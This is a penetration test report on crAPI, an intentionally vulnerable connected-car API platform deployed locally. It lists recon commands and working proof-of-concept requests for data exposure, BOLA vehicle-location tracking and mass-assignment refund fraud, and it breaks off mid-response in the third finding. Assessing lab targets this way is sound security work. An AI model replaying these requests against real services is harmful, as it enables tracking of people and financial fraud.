<div align="center">

# Vulnerability Assessment & Penetration Testing (VAPT) Report

### Connected-Car Web & REST API Platform (crAPI)

**Engagement Classification:** Confidential — Grey-Box Security Assessment  
**Assessment Date:** November 27–28, 2026  
**Target Environment:** Local Containerized Deployment (`127.0.0.1`)  
**Standards Alignment:** OWASP Top 10 (2021) · OWASP API Security Top 10 (2023) · NIST SP 800-115 · MITRE CWE

</div>

---

<table>
  <thead>
    <tr>
      <th>Document Control</th>
      <th>Details</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Client / System Under Test</strong></td>
      <td>Connected-Car Web &amp; REST API Platform (crAPI)</td>
    </tr>
    <tr>
      <td><strong>Assessment Type</strong></td>
      <td>Grey-Box Web Application &amp; REST API Penetration Test</td>
    </tr>
    <tr>
      <td><strong>Primary Entry Points</strong></td>
      <td>Web/API Gateway (<code>http://localhost:8888</code>) · Mail Service UI (<code>http://localhost:8025</code>) · S3 Object Storage (<code>http://localhost:9000</code>)</td>
    </tr>
    <tr>
      <td><strong>Report Status</strong></td>
      <td>Final Engagement Report · 1 Critical, 4 High, 2 Medium, 1 Low &amp; 2 Informational Findings Confirmed</td>
    </tr>
    <tr>
      <td><strong>Evidence Repository</strong></td>
      <td><code>evidence/01-reconnaissance/</code> · <code>evidence/02-findings/</code> · <code>evidence/zap-scan-report.html</code></td>
    </tr>
  </tbody>
</table>

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Assessment Scope & Methodology](#2-assessment-scope--methodology)
3. [Attack Surface & Reconnaissance Summary](#3-attack-surface--reconnaissance-summary)
4. [Detailed Technical Findings](#4-detailed-technical-findings)
5. [Remediation Roadmap](#5-remediation-roadmap)

---

## 1. Executive Summary

### 1.1 Engagement Overview

A formal grey-box Vulnerability Assessment and Penetration Testing (VAPT) engagement was conducted against the **Connected-Car Web & REST API Platform (crAPI)** and its supporting object storage tier. The objective of this assessment was to evaluate the security posture of the public-facing web gateway, backend microservice routing layer, authentication and authorization controls, REST API endpoints, and cloud-compatible S3 document storage against industry-recognized threat models.

Comprehensive network discovery, service fingerprinting, unauthenticated API endpoint enumeration, automated Dynamic Application Security Testing (DAST) via OWASP ZAP (`v2.17.0`) with manual false-positive triage, authenticated API penetration testing, and cloud storage access-control validation have been completed. Across the engagement, **1 Critical-severity vulnerability** (`CRAPI-004`: Full-Read Server-Side Request Forgery in Mechanic Contact API), **4 High-severity vulnerabilities** (`CRAPI-002`: Broken Object Level Authorization in Vehicle Location API; `CRAPI-003`: Mass Assignment / Order Status Manipulation in Shop Orders API; `CRAPI-005`: Broken Function Level Authorization on Admin Video Deletion Endpoint; `CRAPI-008`: Unauthenticated Cloud S3 Bucket Object Listing & Arbitrary File Exposure), **2 Medium-severity vulnerabilities** (`CRAPI-001`: Excessive Data Exposure via Community Posts API; `CRAPI-006`: Missing HTTP Security Headers across Gateway and Static Assets), **1 Low-severity vulnerability** (`CRAPI-007`: Web Server Version Disclosure via `Server: openresty/1.27.1.2`), and **2 Informational observations** (`INFO-001`: 7-day unrevokable RS256 JWT lifetime; `INFO-002`: wildcard `access-control-allow-origin: *` CORS header) have been confirmed and documented alongside the verified attack surface and baseline controls.

### 1.2 Overall Risk Posture (Summary Matrix)

> *Note: The risk metrics below represent the final consolidated findings from authenticated grey-box API testing, manually triaged automated DAST scanning (`evidence/zap-scan-report.html`), and cloud S3 object storage testing.*

<table>
  <thead>
    <tr>
      <th>Severity Rating</th>
      <th>Badge</th>
      <th>Confirmed Count</th>
      <th>Status</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Critical</strong></td>
      <td><img src="https://img.shields.io/badge/CRITICAL-B91C1C?style=flat-square" alt="CRITICAL" /></td>
      <td align="center"><code>1</code></td>
      <td>Confirmed (<code>CRAPI-004</code>)</td>
    </tr>
    <tr>
      <td><strong>High</strong></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td align="center"><code>4</code></td>
      <td>Confirmed (<code>CRAPI-002</code>, <code>CRAPI-003</code>, <code>CRAPI-005</code>, <code>CRAPI-008</code>)</td>
    </tr>
    <tr>
      <td><strong>Medium</strong></td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td align="center"><code>2</code></td>
      <td>Confirmed (<code>CRAPI-001</code>, <code>CRAPI-006</code>)</td>
    </tr>
    <tr>
      <td><strong>Low</strong></td>
      <td><img src="https://img.shields.io/badge/LOW-2563EB?style=flat-square" alt="LOW" /></td>
      <td align="center"><code>1</code></td>
      <td>Confirmed (<code>CRAPI-007</code>)</td>
    </tr>
    <tr>
      <td><strong>Informational</strong></td>
      <td><img src="https://img.shields.io/badge/INFO-4B5563?style=flat-square" alt="INFO" /></td>
      <td align="center"><code>2</code></td>
      <td>Observed (<code>INFO-001</code>, <code>INFO-002</code> — 7-Day Unrevokable RS256 JWT Lifetime; Wildcard <code>access-control-allow-origin: *</code> CORS Header)</td>
    </tr>
  </tbody>
  <tfoot>
    <tr>
      <td colspan="2"><strong>Overall Engagement Risk Rating</strong></td>
      <td colspan="2"><img src="https://img.shields.io/badge/CRITICAL-B91C1C?style=flat-square" alt="CRITICAL" /> <img src="https://img.shields.io/badge/1%20CRIT%20%7C%204%20HIGH%20%7C%202%20MED%20%7C%201%20LOW%20%7C%202%20INFO-374151?style=flat-square" alt="1 CRIT | 4 HIGH | 2 MED | 1 LOW | 2 INFO" /></td>
    </tr>
  </tfoot>
</table>

### 1.3 Key Strengths Observed

During baseline reconnaissance and unauthenticated API surface probing, the following positive defensive controls were observed:

- **Default-Deny Gateway Authentication Enforcement (`HTTP 401`)**: Unauthenticated `GET` probes across 295 common API routes under `/identity/api/` and `/community/api/` uniformly triggered `HTTP 401 Unauthorized` responses with a standardized 49-byte body (`3 words, 2 lines`). No unauthenticated administrative, Swagger/OpenAPI documentation (`/api-docs`, `/apidocs/swagger.json`, `/openapi.json`), or diagnostic endpoints were exposed over the tested paths.
- **Absence of Verbose Error Leakage**: Unauthenticated API probes did not disclose stack traces, internal framework banners, or backend database errors, and uniform response sizes (`49 bytes`) prevented unauthenticated route-existence inference via response length side-channels.
- **Minimal Host Port Exposure & Internal Network Isolation**: Port scanning confirmed only the OpenResty web gateway (`8888/tcp`) and the MailHog inspection interface (`8025/tcp`) bound to `127.0.0.1`, while backend microservices (`crapi-identity`, `crapi-community`, `crapi-workshop`, `crapi-chatbot`) and data stores (`postgresdb`, `mongodb`, `chromadb`) remain isolated on the internal container network.

---

## 2. Assessment Scope & Methodology

### 2.1 Target Architecture & Scope

The engagement covers the containerized **Connected-Car Web & REST API Platform (crAPI)** operating in a grey-box context, where the assessor has visibility into the deployment topology alongside external black-box probing of exposed service interfaces.

<table>
  <thead>
    <tr>
      <th>Component</th>
      <th>Host Binding / Port</th>
      <th>Gateway Prefix / Role</th>
      <th>Technology / Fingerprint</th>
      <th>In Scope</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Web &amp; API Gateway</strong> (<code>crapi-web</code>)</td>
      <td><code>127.0.0.1:8888/tcp</code></td>
      <td><code>/</code> (Reverse Proxy &amp; SPA)</td>
      <td>OpenResty <code>1.27.1.2</code></td>
      <td align="center">Yes</td>
    </tr>
    <tr>
      <td><strong>Mail Inspection Service</strong> (<code>mailhog</code>)</td>
      <td><code>127.0.0.1:8025/tcp</code></td>
      <td>Web Mail UI (OTP / Notifications)</td>
      <td>Golang <code>net/http</code> server</td>
      <td align="center">Yes</td>
    </tr>
    <tr>
      <td><strong>Identity Microservice</strong> (<code>crapi-identity</code>)</td>
      <td>Internal <code>8080/tcp</code></td>
      <td><code>/identity</code></td>
      <td>Proxied via <code>crapi-web</code></td>
      <td align="center">Yes</td>
    </tr>
    <tr>
      <td><strong>Community Microservice</strong> (<code>crapi-community</code>)</td>
      <td>Internal <code>8087/tcp</code></td>
      <td><code>/community</code></td>
      <td>Proxied via <code>crapi-web</code></td>
      <td align="center">Yes</td>
    </tr>
    <tr>
      <td><strong>Workshop Microservice</strong> (<code>crapi-workshop</code>)</td>
      <td>Internal <code>8000/tcp</code></td>
      <td><code>/workshop</code></td>
      <td>Proxied via <code>crapi-web</code></td>
      <td align="center">Yes</td>
    </tr>
    <tr>
      <td><strong>Object Storage Service</strong> (S3-Compatible)</td>
      <td><code>127.0.0.1:9000/tcp</code></td>
      <td><code>/crapi-vehicle-docs/*</code> (Bucket Storage)</td>
      <td><code>Server: Silo</code> (S3 REST XML API)</td>
      <td align="center">Yes</td>
    </tr>
  </tbody>
</table>

### 2.2 Standards & Testing Methodology

Testing activities are structured in alignment with the following industry frameworks:

- **NIST SP 800-115** (*Technical Guide to Information Security Testing and Assessment*): Structured discovery, enumeration, vulnerability validation, and reporting lifecycle.
- **OWASP API Security Top 10 (2023)**: Focused evaluation of Broken Object Level Authorization (API1), Broken Authentication (API2), Broken Object Property Level Authorization (API3), Unrestricted Resource Consumption (API4), Broken Function Level Authorization (API5), Server-Side Request Forgery (API7), Security Misconfiguration (API8), and Improper Inventory Management (API9).
- **OWASP Top 10 (2021)**: Coverage of injection flaws, cryptographic failures, insecure design, and access control weaknesses across the web tier.
- **MITRE CWE**: Root-cause classification of all identified weaknesses for engineering remediation mapping.

#### Execution Workflow

1. **Service Discovery & Fingerprinting**: Identify active TCP ports, application server banners, and reverse-proxy routing topologies.
2. **API Surface Enumeration & Baseline Calibration**: Perform wordlist-driven endpoint discovery (`wordlists/api-words.txt`) with response-size calibration to eliminate gateway catch-all false positives.
3. **Authenticated Assessment & Exploitation**: Obtain authenticated user contexts (stored locally in `evidence/session-tokens.txt`, excluded from version control) to evaluate authorization boundaries, token handling, and business logic across `/identity`, `/workshop`, and `/community`.
4. **Validation, Impact Analysis & Reporting**: Document reproducible proof-of-concept evidence in `evidence/02-findings/` and prioritize remediation actions by risk.

---

## 3. Attack Surface & Reconnaissance Summary

### 3.1 Exposed Ports & Service Fingerprinting

Active service and version detection was performed against the target host using Nmap (`7.98`) at `2026-11-27 10:29 +0530`:

```bash
nmap -sV -p 8025,8888 localhost
```

<table>
  <thead>
    <tr>
      <th>Port / Protocol</th>
      <th>State</th>
      <th>Service</th>
      <th>Observed Nmap Version Banner</th>
      <th>Mapped Application Component</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>8025/tcp</code></td>
      <td><code>open</code></td>
      <td><code>http</code></td>
      <td><code>Golang net/http server (Go-IPFS json-rpc or InfluxDB API)</code></td>
      <td><code>mailhog</code> (Test SMTP/Web Mail UI)</td>
    </tr>
    <tr>
      <td><code>8888/tcp</code></td>
      <td><code>open</code></td>
      <td><code>http</code></td>
      <td><code>OpenResty web app server 1.27.1.2</code></td>
      <td><code>crapi-web</code> (Primary Web &amp; API Gateway)</td>
    </tr>
  </tbody>
</table>

- **Scan Telemetry**: Host `127.0.0.1` confirmed up with `0.000012s` latency; 1 host scanned in `6.16 seconds` (`::1` not scanned).

<details>
<summary><strong>Evidence 3.1:</strong> Nmap Service &amp; Version Detection Output (<code>01-nmap-service-enumeration.png</code>)</summary>

<br />

![Nmap Service Enumeration](../evidence/01-reconnaissance/01-nmap-service-enumeration.png)

</details>

### 3.2 Microservice Routing Architecture

All client-facing API traffic enters through the OpenResty reverse proxy on port `8888/tcp`, which routes requests to internal backend services based on URI path prefixes:

| Gateway URI Prefix | Target Backend Service | Internal Port | Primary Functional Domain |
| :--- | :--- | :---: | :--- |
| `/identity/*` | `crapi-identity` | `8080` | Registration, authentication, JWT issuance, user profile & vehicle identity |
| `/workshop/*` | `crapi-workshop` | `8000` | Mechanic service requests, parts shop, orders, and coupon workflows |
| `/community/*` | `crapi-community` | `8087` | Community forum posts, comments, and vehicle owner interactions |

### 3.3 Endpoint Fuzzing & False-Positive Filtering Methodology

To map unauthenticated API endpoints beneath the gateway prefixes, `ffuf` (`v2.1.0-dev`) was executed against `/identity/api/FUZZ` and `/community/api/FUZZ` using the curated 295-entry wordlist (`wordlists/api-words.txt`).

#### Step A: Unfiltered Baseline Enumeration (`/identity/api/FUZZ`)

```bash
ffuf -u http://localhost:8888/identity/api/FUZZ -w wordlists/api-words.txt -mc 200,401,403,405
```

- **Configuration**: Method `GET`, Threads `40`, Timeout `10s`, Follow Redirects `false`, Calibration `false`, Status Matcher `200,401,403,405`.
- **Observation**: All `295/295` candidate paths completed in `0:00:01` (`222 req/sec`, `0` errors) and matched `HTTP 401` with identical response metrics: **`Size: 49`, `Words: 3`, `Lines: 2`**.
- **Analytical Conclusion**: Because the gateway/authentication filter returns a uniform 49-byte `401 Unauthorized` response for every unmatched or unauthenticated path under `/identity/api/`, status-code matching alone produces a 100% false-positive rate (e.g., flagging non-existent routes alongside valid paths such as `api/auth/logout`, `api/api-docs`, `openapi.json`, and `api/v4/users`).

<details>
<summary><strong>Evidence 3.2:</strong> Unfiltered <code>ffuf</code> Run Showing Uniform 49-Byte 401 Baseline (<code>02-ffuf-identity-unfiltered-401-baseline.png</code>)</summary>

<br />

![ffuf Unfiltered 401 Baseline](../evidence/01-reconnaissance/02-ffuf-identity-unfiltered-401-baseline.png)

</details>

<details>
<summary><strong>Evidence 3.3:</strong> Completion Summary of Unfiltered <code>ffuf</code> Enumeration — 295/295 Requests (<code>03-ffuf-identity-unfiltered-summary.png</code>)</summary>

<br />

![ffuf Unfiltered Summary](../evidence/01-reconnaissance/03-ffuf-identity-unfiltered-summary.png)

</details>

#### Step B: Response-Size Calibration (`-fs 49`)

To suppress the catch-all 49-byte `401` signature and isolate any genuinely anomalous endpoints, `ffuf` was re-executed with size filtering (`-fs 49`) across both `/identity/api/` and `/community/api/`:

```bash
ffuf -u http://localhost:8888/identity/api/FUZZ -w wordlists/api-words.txt -mc 200,401,403,405 -fs 49
ffuf -u http://localhost:8888/community/api/FUZZ -w wordlists/api-words.txt -mc 200,401,403,405 -fs 49
```

- **Result**: Both scans completed `295/295` requests (`0` errors) with **zero** non-49-byte responses returned.
- **Next Operational Action**: Unauthenticated dictionary fuzzing confirms that gateway-level `401` gating prevents blind route enumeration on these prefixes. Further endpoint discovery requires authenticated JWT session headers and client-side SPA/OpenAPI traffic inspection.

<details>
<summary><strong>Evidence 3.4:</strong> Size-Filtered <code>ffuf</code> Enumeration (<code>-fs 49</code>) Across Identity &amp; Community Prefixes (<code>04-ffuf-size-filtered-enumeration.png</code>)</summary>

<br />

![ffuf Size-Filtered Enumeration](../evidence/01-reconnaissance/04-ffuf-size-filtered-enumeration.png)

</details>

---

## 4. Detailed Technical Findings

> *This section documents confirmed technical vulnerabilities and security observations identified during authenticated API assessment and manually triaged automated DAST scanning (`evidence/zap-scan-report.html`). Supporting evidence artifacts are archived in `evidence/02-findings/`.*

### 4.1 Findings Register

<table>
  <thead>
    <tr>
      <th>ID</th>
      <th>Finding Title</th>
      <th>Severity</th>
      <th>OWASP / CWE</th>
      <th>Affected Endpoint</th>
      <th>Status</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>CRAPI-004</code></td>
      <td><a href="#crapi-004-full-read-server-side-request-forgery-ssrf-in-mechanic-contact-api">Full-Read Server-Side Request Forgery (SSRF) in Mechanic Contact API</a></td>
      <td><img src="https://img.shields.io/badge/CRITICAL-B91C1C?style=flat-square" alt="CRITICAL" /></td>
      <td><code>API7:2023 / CWE-918</code></td>
      <td><code>POST /workshop/api/merchant/contact_mechanic</code></td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>CRAPI-002</code></td>
      <td><a href="#crapi-002-broken-object-level-authorization-bola--idor-in-vehicle-location-api">Broken Object Level Authorization (BOLA / IDOR) in Vehicle Location API</a></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>API1:2023 / CWE-639</code></td>
      <td><code>GET /identity/api/v2/vehicle/{vehicleId}/location</code></td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>CRAPI-003</code></td>
      <td><a href="#crapi-003-mass-assignment--order-status-manipulation-in-shop-orders-api">Mass Assignment / Order Status Manipulation in Shop Orders API</a></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>API3:2023 / CWE-915</code></td>
      <td><code>PUT /workshop/api/shop/orders/{orderId}</code></td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>CRAPI-005</code></td>
      <td><a href="#crapi-005-broken-function-level-authorization-bfla-on-admin-video-deletion-endpoint">Broken Function Level Authorization (BFLA) on Admin Video Deletion Endpoint</a></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>API5:2023 / CWE-285</code></td>
      <td><code>DELETE /identity/api/v2/admin/videos/{videoId}</code></td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>CRAPI-008</code></td>
      <td><a href="#crapi-008-unauthenticated-cloud-s3-bucket-object-listing--arbitrary-file-exposure">Unauthenticated Cloud S3 Bucket Object Listing &amp; Arbitrary File Exposure</a></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><code>A01:2021 / CWE-284</code></td>
      <td><code>GET http://localhost:9000/crapi-vehicle-docs/?list-type=2</code></td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>CRAPI-001</code></td>
      <td><a href="#crapi-001-excessive-data-exposure-via-community-posts-api">Excessive Data Exposure via Community Posts API</a></td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td><code>API3:2023 / CWE-359</code></td>
      <td><code>GET /community/api/v2/community/posts/recent</code></td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>CRAPI-006</code></td>
      <td><a href="#crapi-006-missing-http-security-headers-csp-x-frame-options-x-content-type-options">Missing HTTP Security Headers (CSP, X-Frame-Options, X-Content-Type-Options)</a></td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td><code>A05:2021 / CWE-693, CWE-1021</code></td>
      <td><code>GET http://localhost:8888/</code> &amp; Static Assets</td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>CRAPI-007</code></td>
      <td><a href="#crapi-007-web-server-version-disclosure-openresty12712">Web Server Version Disclosure (<code>openresty/1.27.1.2</code>)</a></td>
      <td><img src="https://img.shields.io/badge/LOW-2563EB?style=flat-square" alt="LOW" /></td>
      <td><code>A05:2021 / CWE-497</code></td>
      <td>System-Wide HTTP Responses (<code>Server</code> Header)</td>
      <td>Confirmed</td>
    </tr>
    <tr>
      <td><code>INFO-001</code></td>
      <td><a href="#info-001-extended-7-day-unrevokable-rs256-jwt-lifetime">Extended 7-Day Unrevokable RS256 JWT Lifetime</a></td>
      <td><img src="https://img.shields.io/badge/INFO-4B5563?style=flat-square" alt="INFO" /></td>
      <td><code>API2:2023 / CWE-613</code></td>
      <td>Identity Token Issuance (<code>/identity/api/auth/*</code>)</td>
      <td>Observed</td>
    </tr>
    <tr>
      <td><code>INFO-002</code></td>
      <td><a href="#info-002-permissive-wildcard-cors-policy-on-workshop-api-endpoints">Permissive Wildcard CORS Policy on Workshop API Endpoints</a></td>
      <td><img src="https://img.shields.io/badge/INFO-4B5563?style=flat-square" alt="INFO" /></td>
      <td><code>API8:2023 / CWE-942</code></td>
      <td><code>/workshop/api/*</code> (<code>access-control-allow-origin: *</code>)</td>
      <td>Observed</td>
    </tr>
  </tbody>
</table>

### 4.2 Confirmed Findings

<div align="left">

#### `[CRAPI-001]` Excessive Data Exposure via Community Posts API

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/MEDIUM-D97706?style=flat-square" alt="MEDIUM" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>6.5 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP API3:2023 — Broken Object Property Level Authorization</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-359 (Exposure of Private Personal Information to an Unauthorized Actor)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-community</code> (proxied via <code>crapi-web</code>)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td><code>GET /community/api/v2/community/posts/recent</code></td>
    </tr>
  </tbody>
</table>

</div>

- **Description**: While the web application UI renders only public author nicknames (`Adam`, `Pogba`, `Robot`) alongside community post titles and body text, the backend API returns the complete internal user object inside each post's `author` JSON object. Specifically, authenticated responses expose private user email addresses (`adam007@example.com`, `pogba006@example.com`, `robot001@example.com`), sequential integer user identifiers (`authorid`), account creation timestamps, and private `vehicleid` UUIDs (`f89b5f21-7829-45cb-a650-299a61090378`, `cd515c12-0fc1-48ae-8b61-9230b70a845b`, `4bae9968-ec7f-4de3-a3a0-ba1b2ab5e5e5`).
- **Business & Security Impact**: Returning unmasked internal user properties to any authenticated peer violates data minimization and exposes customer PII (`email`) for targeted phishing or credential-stuffing campaigns. More critically, leaking other users' private `vehicleid` UUIDs and sequential `authorid` values eliminates object identifier unpredictability and provides valid target identifiers that facilitate chained Broken Object Level Authorization (BOLA / IDOR) attacks against vehicle-scoped endpoints.
- **Steps to Reproduce**:
  1. Authenticate to the platform as a standard user and capture a valid Bearer JWT (`$TOKEN`).
  2. Issue an authenticated `GET` request to `/community/api/v2/community/posts/recent` via the web gateway (`http://localhost:8888`).
  3. Inspect the returned JSON payload and observe the exposed `author.email`, `author.vehicleid`, and `authorid` attributes across all returned community posts.

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> Authenticated <code>curl</code> Request, Redacted JSON Response &amp; Screenshot (<code>finding-01-excessive-data-exposure.png</code>)</summary>

**Authenticated Request:**

```bash
curl -s -H "Authorization: Bearer <REDACTED_JWT>" http://localhost:8888/community/api/v2/community/posts/recent | python3 -m json.tool | head -n 55
```

**Observed JSON Response (JWT &amp; session context redacted):**

```json
{
    "posts": [
        {
            "id": "YRD5MCC8ig2SS8yzoZHzTi",
            "title": "Title 3",
            "content": "Hello world 3",
            "author": {
                "nickname": "Robot",
                "email": "robot001@example.com",
                "vehicleid": "4bae9968-ec7f-4de3-a3a0-ba1b2ab5e5e5",
                "profile_pic_url": "",
                "created_at": "2026-11-26T14:54:06.911Z"
            },
            "comments": [],
            "authorid": 3,
            "CreatedAt": "2026-11-26T14:54:06.911Z"
        },
        {
            "id": "Fb9qsGa59pLnfkDFTXaqdk",
            "title": "Title 2",
            "content": "Hello world 2",
            "author": {
                "nickname": "Pogba",
                "email": "pogba006@example.com",
                "vehicleid": "cd515c12-0fc1-48ae-8b61-9230b70a845b",
                "profile_pic_url": "",
                "created_at": "2026-11-26T14:54:06.909Z"
            },
            "comments": [],
            "authorid": 2,
            "CreatedAt": "2026-11-26T14:54:06.909Z"
        },
        {
            "id": "2QPzwDzRWbP9Rbf3ALQxSJ",
            "title": "Title 1",
            "content": "Hello world 1",
            "author": {
                "nickname": "Adam",
                "email": "adam007@example.com",
                "vehicleid": "f89b5f21-7829-45cb-a650-299a61090378",
                "profile_pic_url": "",
                "created_at": "2026-11-26T14:54:06.898Z"
            },
            "comments": [],
            "authorid": 1,
            "CreatedAt": "2026-11-26T14:54:06.898Z"
        }
    ],
    "next_offset": null,
    "previous_offset": null,
    "total": 3
}
```

<br />

![Excessive Data Exposure via Community Posts API](../evidence/02-findings/finding-01-excessive-data-exposure.png)

</details>

- **Remediation Recommendation**: Enforce a strict response Data Transfer Object (DTO) / serializer on `GET /community/api/v2/community/posts/recent` (and any related community post/comment endpoints) so that only explicitly allowlisted public author properties (`nickname` and `profile_pic_url`) are serialized to the client. Strip `email`, `vehicleid`, `authorid`, and internal account metadata from the public response model, and implement automated API contract tests to verify sensitive fields are never exposed.

---

<div align="left">

#### `[CRAPI-002]` Broken Object Level Authorization (BOLA / IDOR) in Vehicle Location API

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>7.5 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP API1:2023 — Broken Object Level Authorization</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-639 (Authorization Bypass Through User-Controlled Key)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-identity</code> (proxied via <code>crapi-web</code>)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td><code>GET /identity/api/v2/vehicle/{vehicleId}/location</code></td>
    </tr>
  </tbody>
</table>

</div>

- **Description**: The vehicle location telemetry endpoint verifies only that the caller presents a valid Bearer JWT, without validating whether the authenticated principal owns or is authorized to access the requested `vehicleId` resource. Consequently, any authenticated user can supply an arbitrary vehicle UUID in the path parameter and retrieve another customer's vehicle telemetry and owner profile fields.
- **Business & Security Impact**: Chained directly with `CRAPI-001` (which leaks peer `vehicleid` UUIDs via the Community Posts API), an authenticated attacker can enumerate and track the real-time GPS coordinates (`latitude: 32.778889`, `longitude: -91.919243`), full names (`Adam`), and email addresses (`adam007@example.com`) of arbitrary vehicle owners, creating severe customer privacy, physical safety, and regulatory exposure.
- **Steps to Reproduce**:
  1. Authenticate as a standard customer account and capture a valid Bearer JWT (`$TOKEN`).
  2. Obtain a target customer's `vehicleid` UUID (`f89b5f21-7829-45cb-a650-299a61090378` belonging to `Adam`) from `GET /community/api/v2/community/posts/recent` (`CRAPI-001`).
  3. Issue an authenticated `GET` request to `/identity/api/v2/vehicle/f89b5f21-7829-45cb-a650-299a61090378/location` using the attacker's Bearer JWT and observe `HTTP 200 OK` with the victim's GPS location and PII.

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> Authenticated <code>curl</code> Request, JSON Response &amp; Screenshot (<code>finding-02-bola-vehicle-location.png</code>)</summary>

**Authenticated Request:**

```bash
curl -s -H "Authorization: Bearer <REDACTED_JWT>" http://localhost:8888/identity/api/v2/vehicle/f89b5f21-7829-45cb-a650-299a61090378/location | python3 -m json.tool
```

**Observed JSON Response:**

```json
{
    "carId": "f89b5f21-7829-45cb-a650-299a61090378",
    "vehicleLocation": {
        "id": 1,
        "latitude": "32.778889",
        "longitude": "-91.919243"
    },
    "fullName": "Adam",
    "email": "adam007@example.com"
}
```

<br />

![BOLA / IDOR in Vehicle Location API](../evidence/02-findings/finding-02-bola-vehicle-location.png)

</details>

- **Remediation Recommendation**: Enforce server-side object ownership validation (`vehicle.owner_id == current_user.id`) within the `crapi-identity` handler before querying or returning telemetry data for `{vehicleId}`, returning `HTTP 403 Forbidden` (or `404 Not Found`) on unauthorized access attempts. Additionally, minimize the telemetry response schema so redundant owner PII (`fullName`, `email`) is not returned alongside GPS coordinates.

---

<div align="left">

#### `[CRAPI-003]` Mass Assignment / Order Status Manipulation in Shop Orders API

<table>
  <tbody>
    <tr>
      <td><strong>Severity</strong></td>
      <td><img src="https://img.shields.io/badge/HIGH-EA580C?style=flat-square" alt="HIGH" /></td>
      <td><strong>CVSS v3.1 Score</strong></td>
      <td><code>7.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:L)</code></td>
    </tr>
    <tr>
      <td><strong>OWASP Mapping</strong></td>
      <td><code>OWASP API3:2023 — Broken Object Property Level Authorization (Mass Assignment)</code></td>
      <td><strong>MITRE CWE</strong></td>
      <td><code>CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)</code></td>
    </tr>
    <tr>
      <td><strong>Affected Component</strong></td>
      <td><code>crapi-workshop</code> (proxied via <code>crapi-web</code>)</td>
      <td><strong>Affected Endpoint</strong></td>
      <td><code>PUT /workshop/api/shop/orders/{orderId}</code></td>
    </tr>
  </tbody>
</table>

</div>

- **Description**: The shop order update endpoint binds client-supplied JSON properties directly to the underlying order model without enforcing an explicit field allowlist or server-side state-machine validation. By injecting the `"status": "returned"` attribute into a `PUT` request for an existing order (`id: 11`), an authenticated customer can arbitrarily transition the order state to `returned` without undergoing an authorized return verification process.
- **Business & Security Impact**: Manipulating the order `status` to `"returned"` triggers an automated `$10.00` wallet credit refund—restoring the customer's available balance from `$30` back to `$40`—while the customer retains the purchased item (`Wheel`). Repeated exploitation enables unbounded fraudulent balance restoration, inventory loss, and order accounting integrity corruption.
- **Steps to Reproduce**:
  1. Authenticate as a customer and purchase an item from the shop (e.g., `Wheel` at `$10.00`, creating order `id: 11` and reducing the available balance from `$40` to `$30`).
  2. Replay or modify `PUT /workshop/api/shop/orders/11` in Burp Suite Repeater with a JSON body containing `"product_id": 2`, `"quantity": 1`, and `"status": "returned"`.
  3. Confirm the server responds with `HTTP/1.1 200 OK` and `"status": "returned"`, then reload `/shop` to observe the available balance restored to `$40`.

<details>
<summary><strong>Proof of Concept &amp; Evidence:</strong> Burp Suite Repeater Request/Response &amp; Shop Balance Screenshots (<code>finding-03-mass-assignment-burp-request.png</code>, <code>finding-03-mass-assignment-balance-refund.png</code>)</summary>

**HTTP Request (Burp Suite Repeater — JWT redacted):**

```http
PUT /workshop/api/shop/orders/11 HTTP/1.1
Host: localhost:8888
Authorization: Bearer <REDACTED_JWT>
Content-Type: application/json
Content-Length: 66

{
  "product_id":2,
  "quantity":1,
  "status":"returned"
}
```

**Observed HTTP Response (`200 OK`):**

```http
HTTP/1.1 200 OK
Server: openresty/1.27.1.2
Date: Fri, 27 Nov 2026 13:13:47 GMT
Content-Type: application/json
Content-Length: 298

{
  "orders":{
